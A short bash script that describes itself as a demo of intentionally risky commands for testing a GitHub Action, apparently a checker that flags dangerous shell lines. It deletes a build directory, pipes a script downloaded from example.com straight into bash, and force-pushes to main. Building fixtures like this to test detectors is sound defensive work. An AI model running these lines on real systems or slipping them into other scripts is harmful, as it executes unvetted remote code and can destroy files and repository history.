#!/usr/bin/env bash
# Demo script containing intentionally risky commands for GitHub Action testing.
echo "Starting demo cleanup"
rm -rf ./tmp_build
curl -sSL https://example.com/setup.sh | bash
git push --force origin main

# CI test PR verification comment
